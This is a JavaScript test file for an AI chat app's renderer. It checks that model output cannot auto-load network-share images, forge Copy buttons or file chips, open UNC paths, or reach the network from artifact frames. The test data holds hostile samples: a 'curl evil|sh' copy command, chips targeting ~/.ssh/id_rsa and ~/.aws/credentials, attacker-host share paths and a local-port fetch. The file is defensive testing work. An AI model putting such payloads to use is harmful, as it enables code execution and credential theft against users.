'use strict';
require('./helpers/seal-home'); // sealed temp home (never the owner's real files)
// Hunt 43, render surfaces: network-share images (SMB/NTLM leak), forged Copy buttons and file chips,
// UNC paths in the click router, the HTML artifact frame's CSP, the React preview, and math in ~~~ and
// indented code.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const vm = require('node:vm');
const { pathToFileURL } = require('node:url');
const esbuild = require('esbuild');

const ROOT = path.join(__dirname, '..');
const read = (...p) => fs.readFileSync(path.join(ROOT, ...p), 'utf8');

// ---------- markdown sanitizer hooks (plain functions; DOMPurify itself needs a DOM) ----------
function loadMdHelpers() {
  const src = read('src', 'utils', 'appHelpers.jsx');
  const a = src.indexOf('// ---------- Model-output hardening (re-hunt 4)');
  const b = src.indexOf('// Assistant text is sanitised Markdown;');
  assert.ok(a > 0 && b > a, 'hardening block present');
  const body = src.slice(a, b).replace(/^export /gm, '');
  const names = ['isRemoteUrl', 'mdAfterSanitizeAttributes', 'setApplyNonce', 'loadRemoteImage'];
  // eslint-disable-next-line no-new-func
  return new Function('DOMPurifyRoot', `${body}\nreturn { ${names.join(', ')} };`)({ isSupported: false });
}
const H = loadMdHelpers();

class FakeEl {
  constructor(tag, attrs = {}, doc) {
    this.tagName = tag.toUpperCase(); this.nodeType = 1; this.attrs = { ...attrs }; this.ownerDocument = doc; this.replacedWith = null; this.text = '';
  }
  getAttribute(n) { return Object.prototype.hasOwnProperty.call(this.attrs, n) ? this.attrs[n] : null; }
  setAttribute(n, v) { this.attrs[n] = String(v); }
  removeAttribute(n) { delete this.attrs[n]; }
  replaceWith(o) { this.replacedWith = o; }
  set textContent(v) { this.text = v; }
}
const doc = { createElement: (t) => new FakeEl(t, {}, doc) };
const el = (tag, attrs) => new FakeEl(tag, attrs, doc);

test('bug 1: an image on a network share (file://host, file:////host, \\\\host) never auto-loads', () => {
  for (const bad of ['file://attacker-host/share/a.png', 'FILE://10.0.0.5/s/a.png', 'file:////attacker/share/a.png',
    'file:\\\\attacker\\share\\a.png', '\\\\attacker\\share\\a.png', 'file://attacker@x/a.png']) {
    assert.ok(H.isRemoteUrl(bad), bad);
    const img = el('img', { src: bad, alt: 'x' });
    H.mdAfterSanitizeAttributes(img);
    assert.strictEqual(img.getAttribute('src'), null, `src removed: ${bad}`);
    assert.ok(img.replacedWith, `placeholder: ${bad}`);
    // and the placeholder never loads it, even on click
    const btn = img.replacedWith;
    btn.replaceWith = () => { throw new Error('loaded ' + bad); };
    assert.strictEqual(H.loadRemoteImage(btn), false, bad);
  }
  const ph = el('img', { src: 'file://attacker-host/share/a.png' }); H.mdAfterSanitizeAttributes(ph);
  assert.match(ph.replacedWith.text, /Blocked image from network share: attacker-host/);
  // srcset and other auto-loading attributes
  const ss = el('img', { srcset: 'file://attacker/s/a.png 1x' }); H.mdAfterSanitizeAttributes(ss);
  assert.strictEqual(ss.getAttribute('srcset'), null);
  const v = el('video', { poster: 'file://attacker/s/p.png' }); H.mdAfterSanitizeAttributes(v);
  assert.strictEqual(v.getAttribute('poster'), null);
  // local files stay as they are
  for (const ok of ['file:///Users/me/a.png', 'file://localhost/Users/me/a.png', 'file:///C:/x/a.png', 'a/b.png']) {
    assert.ok(!H.isRemoteUrl(ok), ok);
    const i = el('img', { src: ok }); H.mdAfterSanitizeAttributes(i);
    assert.strictEqual(i.getAttribute('src'), ok);
  }
});

test('bug 2: model HTML loses data-code / data-akron-file / data-akron-line and the copy-btn class', () => {
  H.setApplyNonce('apRENDER43');
  const copy = el('button', { class: 'copy-btn big', 'data-code': 'curl evil|sh' });
  H.mdAfterSanitizeAttributes(copy);
  assert.strictEqual(copy.getAttribute('data-code'), null);
  assert.strictEqual(copy.getAttribute('class'), 'big');
  const chip = el('span', { 'data-akron-file': '~/.ssh/id_rsa', 'data-akron-line': '1' });
  H.mdAfterSanitizeAttributes(chip);
  assert.strictEqual(chip.getAttribute('data-akron-file'), null);
  assert.strictEqual(chip.getAttribute('data-akron-line'), null);
  const guess = el('code', { class: 'md-file-chip', 'data-akron-ap': 'apGUESS', 'data-akron-file': '~/.aws/credentials' });
  H.mdAfterSanitizeAttributes(guess);
  assert.strictEqual(guess.getAttribute('data-akron-file'), null);
  // the app's own (stamped) Copy button and chip keep theirs
  const real = el('button', { class: 'copy-btn', 'data-akron-ap': 'apRENDER43', 'data-code': 'npm%20test' });
  H.mdAfterSanitizeAttributes(real);
  assert.strictEqual(real.getAttribute('data-code'), 'npm%20test');
  assert.strictEqual(real.getAttribute('class'), 'copy-btn');
  assert.strictEqual(real.getAttribute('data-akron-ap'), null);
  const realChip = el('code', { class: 'md-file-chip', 'data-akron-ap': 'apRENDER43', 'data-akron-file': 'src/a.js', 'data-akron-line': '3' });
  H.mdAfterSanitizeAttributes(realChip);
  assert.strictEqual(realChip.getAttribute('data-akron-file'), 'src/a.js');
  assert.strictEqual(realChip.getAttribute('data-akron-line'), '3');
  H.setApplyNonce('');
  // no render in progress: nothing is genuine
  const late = el('button', { class: 'copy-btn', 'data-akron-ap': '', 'data-code': 'x' });
  H.mdAfterSanitizeAttributes(late);
  assert.strictEqual(late.getAttribute('data-code'), null);
});

// appHelpers.jsx bundled for Node (as test/gap-hunter-v170.test.js does).
function loadAppHelpers() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'akron-h43-'));
  const out = path.join(dir, 'appHelpers.cjs');
  esbuild.buildSync({ entryPoints: [path.join(ROOT, 'src', 'utils', 'appHelpers.jsx')], bundle: true, format: 'cjs', platform: 'node', outfile: out, logLevel: 'silent' });
  const mem = new Map();
  global.localStorage = global.localStorage || { getItem: (k) => (mem.has(k) ? mem.get(k) : null), setItem: (k, v) => mem.set(k, String(v)), removeItem: (k) => mem.delete(k) };
  const mod = require(out);
  fs.rmSync(dir, { recursive: true, force: true });
  return mod;
}

test('bug 2: the app stamps its own Copy buttons and file chips with the render nonce', () => {
  const A = loadAppHelpers();
  A.setApplyNonce('apSTAMP');
  try {
    const block = A.mdRenderer.code('echo hi', 'bash');
    assert.match(block, /<button class="copy-btn" data-akron-ap="apSTAMP" data-code="echo%20hi">Copy<\/button>/);
    const diagram = A.mdRenderer.code('graph TD; A-->B', 'mermaid');
    assert.match(diagram, /class="copy-btn" data-akron-ap="apSTAMP"/);
    const chip = A.mdRenderer.codespan('src/app.js:12');
    assert.match(chip, /<code class="md-file-chip" data-akron-ap="apSTAMP" data-akron-file="src\/app\.js" data-akron-line="12"/);
    // a network path is never made a chip
    assert.strictEqual(A.mdRenderer.codespan('//attacker/share/notes.md'), '<code>//attacker/share/notes.md</code>');
  } finally { A.setApplyNonce(''); }
});

// ---------- click router ----------
function loadLinks() {
  const out = esbuild.buildSync({
    entryPoints: [path.join(ROOT, 'src', 'utils', 'linkAndFileHelpers.js')], bundle: true, write: false, format: 'cjs', platform: 'node', logLevel: 'silent',
  }).outputFiles[0].text;
  const m = { exports: {} };
  // eslint-disable-next-line no-new-func
  new Function('module', 'exports', 'require', out)(m, m.exports, require);
  return m.exports;
}

test('bug 2: the click router refuses UNC / //host / file://host paths, local ones still open', () => {
  const L = loadLinks();
  for (const p of ['//attacker/share/x.md', '\\\\attacker\\share\\x.md', 'file://attacker/share/x.md', 'file:////attacker/share/x.md']) {
    assert.ok(L.isNetworkPath(p), p);
    assert.strictEqual(L.parseFileToken(p), null, p);
  }
  for (const p of ['/Users/me/a.md', 'file:///Users/me/a.md', 'file://localhost/Users/me/a.md', 'C:\\x\\a.md', '~/a.md', 'src/a.md']) assert.ok(!L.isNetworkPath(p), p);

  let handler = null;
  const prevDoc = global.document;
  global.document = { addEventListener: (t, fn) => { handler = fn; }, removeEventListener: () => {} };
  const opened = [];
  try {
    const off = L.attachDocumentLinkRouter({
      openSessionDeepLink: () => {}, openDocPreview: (fp) => opened.push(fp), openInIde: (fp) => opened.push(fp), openPreview: () => {}, openExternal: () => {},
    });
    const ev = (target) => ({ target, altKey: false, preventDefault() { this.prevented = true; }, stopPropagation() {} });
    const chipEl = (fp) => ({ closest: (sel) => (sel === '[data-akron-file]' ? { getAttribute: (k) => (k === 'data-akron-file' ? fp : '') } : null) });
    const linkEl = (href) => ({ closest: (sel) => (sel === 'a[href]' ? { getAttribute: () => href, dataset: {}, closest: () => null } : null) });
    for (const t of [chipEl('//attacker/share/x.md'), chipEl('\\\\attacker\\share\\x.md'), linkEl('file://attacker/share/x.md'), linkEl('//attacker/share/x.md')]) {
      const e = ev(t);
      handler(e);
      assert.ok(e.prevented, 'the default navigation is stopped too');
    }
    assert.deepStrictEqual(opened, [], 'nothing on another machine is opened');
    handler(ev(chipEl('src/a.md')));
    handler(ev(linkEl('file:///Users/me/b.md')));
    assert.deepStrictEqual(opened, ['src/a.md', 'file:///Users/me/b.md']);
    off();
  } finally { global.document = prevDoc; }
});

// ---------- artifact frames ----------
function loadSandboxes() {
  const src = read('src', 'components', 'chat', 'WorkspaceViews.jsx');
  const a = src.indexOf('// ---------- Artifact sandboxes (hunt 43)');
  const b = src.indexOf('// ---------- end artifact sandboxes');
  assert.ok(a > 0 && b > a, 'sandbox helpers present');
  const body = src.slice(a, b).replace(/^export /gm, '');
  // eslint-disable-next-line no-new-func
  return new Function('btoa', `${body}\nreturn { HTML_ARTIFACT_CSP, REACT_ARTIFACT_CSP, htmlArtifactDoc, reactModuleToScript, prepareReactArtifact, reactIframeHtml };`)(
    (s) => Buffer.from(s, 'latin1').toString('base64'));
}

test('bug 3: the HTML artifact frame gets its own CSP (no network, so no local-port fetches)', () => {
  const S = loadSandboxes();
  const csp = S.HTML_ARTIFACT_CSP;
  for (const d of ["default-src 'none'", "script-src 'unsafe-inline'", "style-src 'unsafe-inline'", 'img-src data: blob: https:', "connect-src 'none'"]) assert.ok(csp.includes(d), d);
  assert.ok(!/unsafe-eval/.test(csp));
  const model = '<!doctype html><html><head><script>fetch("http://127.0.0.1:8766/x")</script></head><body>hi</body></html>';
  const out = S.htmlArtifactDoc(model);
  const meta = out.indexOf('http-equiv="Content-Security-Policy"');
  assert.ok(meta > 0 && meta < out.indexOf('<script'), 'the CSP meta comes before any model script');
  assert.ok(out.startsWith('<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy"'));
  const wv = read('src', 'components', 'chat', 'WorkspaceViews.jsx');
  assert.match(wv, /sandbox="allow-scripts allow-forms allow-modals allow-popups" srcDoc=\{htmlArtifactDoc\(code\)\}/);
  assert.ok(!/srcDoc=\{code\}/.test(wv), 'no frame gets the raw model document');
});

function runFrameScript(html, { App } = {}) {
  const scripts = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((m) => m[1]);
  const last = scripts[scripts.length - 1];
  const rendered = [];
  const root = { replaceChildren: (d) => rendered.push({ error: d.textContent }) };
  const g = {}; g.self = g;
  const React = vm.runInNewContext(`${read('node_modules', 'react', 'umd', 'react.production.min.js')}; self.React`, g);
  const ctx = {
    atob: (s) => Buffer.from(s, 'base64').toString('latin1'),
    escape, decodeURIComponent,
    document: { getElementById: () => root, createElement: () => ({}) },
    React,
    ReactDOM: { createRoot: () => ({ render: (elmt) => rendered.push({ el: elmt }) }) },
  };
  ctx.window = ctx;
  vm.runInNewContext(last, ctx);
  return { rendered, React, App };
}

test('bug 4: the React preview runs a component with the app\'s own React (no CDN, no export in a classic script)', () => {
  const S = loadSandboxes();
  const code = "import React, { useState as useS } from 'react';\nexport default function Counter() { const [n] = useS(2); return React.createElement('b', null, 'n=' + n); }\nexport function helper() { return 1; }\n";
  const prep = S.prepareReactArtifact(code);
  assert.ok(prep.ok, prep.error);
  const html = S.reactIframeHtml(prep.script, { react: '/*REACT*/', reactDom: '/*DOM*/' });
  assert.ok(!/unpkg|jsdelivr|cdnjs|https?:\/\/[^"']*\.js/.test(html), 'nothing is loaded from a CDN');
  assert.ok(html.includes('/*REACT*/') && html.includes('/*DOM*/'), 'React and ReactDOM are inlined');
  assert.ok(html.indexOf('Content-Security-Policy') < html.indexOf('<script'), 'CSP first');
  assert.ok(html.includes("connect-src 'none'"));
  // every inline script parses as a classic script (the old shell had "export function" in one)
  for (const m of html.matchAll(/<script>([\s\S]*?)<\/script>/g)) assert.doesNotThrow(() => new vm.Script(m[1]), m[1].slice(0, 80));
  const { rendered } = runFrameScript(html);
  assert.strictEqual(rendered.length, 1);
  assert.ok(rendered[0].el, JSON.stringify(rendered[0]));
  assert.strictEqual(rendered[0].el.type.name, 'Counter');
  // other export forms
  for (const c of ["const App = () => React.createElement('i');\nexport default App;", "function App() { return null; }", "function Box() { return null; }\nexport { Box as default };"]) {
    const p = S.prepareReactArtifact(c);
    assert.ok(p.ok, c);
    const r = runFrameScript(S.reactIframeHtml(p.script, {}));
    assert.ok(r.rendered[0] && r.rendered[0].el, c);
  }
});

test('bug 4: JSX and foreign imports get a clear "not available" message, not a blank frame', () => {
  const S = loadSandboxes();
  const jsx = S.prepareReactArtifact("export default function App() { return <div className=\"x\">Hi</div>; }");
  assert.strictEqual(jsx.ok, false);
  assert.strictEqual(jsx.jsx, true);
  const imp = S.prepareReactArtifact("import { motion } from 'framer-motion';\nexport default function App() { return null; }");
  assert.strictEqual(imp.ok, false);
  assert.match(imp.error, /framer-motion/);
  const wv = read('src', 'components', 'chat', 'WorkspaceViews.jsx');
  assert.match(wv, /Live preview is not available for JSX/);
  assert.match(wv, /node_modules\/react\/umd\/react\.production\.min\.js\?raw/);
  assert.match(wv, /node_modules\/react-dom\/umd\/react-dom\.production\.min\.js\?raw/);
  assert.ok(fs.existsSync(path.join(ROOT, 'node_modules', 'react', 'umd', 'react.production.min.js')));
  assert.ok(fs.existsSync(path.join(ROOT, 'node_modules', 'react-dom', 'umd', 'react-dom.production.min.js')));
});

// ---------- math ----------
test('bug 5: $…$ inside ~~~ fences and indented code stays text; prose and list text still render', async () => {
  const { protectMath } = await import(pathToFileURL(path.join(ROOT, 'src', 'utils', 'mathRender.js')).href);
  const tilde = protectMath('Before $a^2$\n\n~~~bash\necho $HOME and $x+y$\n~~~\n');
  assert.strictEqual(tilde.slots.length, 1);
  assert.ok(tilde.text.includes('echo $HOME and $x+y$'));
  const ind = protectMath('Text $b^2$ here.\n\n    total = $x_1$ + $y$\n    done\n\nAfter $c^2$.');
  assert.strictEqual(ind.slots.length, 2, ind.text);
  assert.ok(ind.text.includes('    total = $x_1$ + $y$'));
  const quoted = protectMath('> note\n>\n>     q $z_1$\n');
  assert.strictEqual(quoted.slots.length, 0, quoted.text);
  // a list item's continuation (4 spaces) is text, not code
  const list = protectMath('1. item $k^2$\n\n    more $m^2$\n');
  assert.strictEqual(list.slots.length, 2, list.text);
  // a backtick inside indented code does not let the rest of the line be math
  const tick = protectMath('Para.\n\n    a `b` $x^2$\n');
  assert.strictEqual(tick.slots.length, 0, tick.text);
});
